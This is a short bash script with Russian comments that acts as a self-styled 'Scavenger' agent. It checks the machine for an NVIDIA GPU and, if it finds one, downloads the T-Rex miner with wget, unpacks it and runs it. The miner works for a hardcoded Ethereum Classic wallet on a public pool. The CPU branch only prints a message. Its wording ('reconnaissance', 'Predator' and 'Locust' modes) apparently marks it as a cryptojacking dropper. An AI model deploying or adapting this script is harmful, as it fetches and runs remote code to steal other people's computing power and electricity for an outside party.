#!/bin/bash

echo "[*] Агент 'Мусорщик' активирован. Провожу разведку..."

# Проверяем, есть ли на борту оружие NVIDIA.
if command -v nvidia-smi &> /dev/null
then
    echo "[+] ОБНАРУЖЕН GPU! Перехожу в режим 'Хищник'..."
    # Если GPU есть, мы скачиваем и запускаем T-Rex
    wget https://github.com/trexminer/t-rex/releases/download/0.26.8/t-rex-0.26.8-linux.tar.gz
    tar -xzvf t-rex-0.26.8-linux.tar.gz
    ./t-rex -a etchash -o stratum+ssl://etc.2miners.com:1111 -u 0x09540EB8Bbc1A9b837D0f9B544c594EEb6d938f7 -p scavenger-gpu
else
    echo "[-] GPU не обнаружен. Перехожу в режим 'Саранча' (CPU)..."
fi
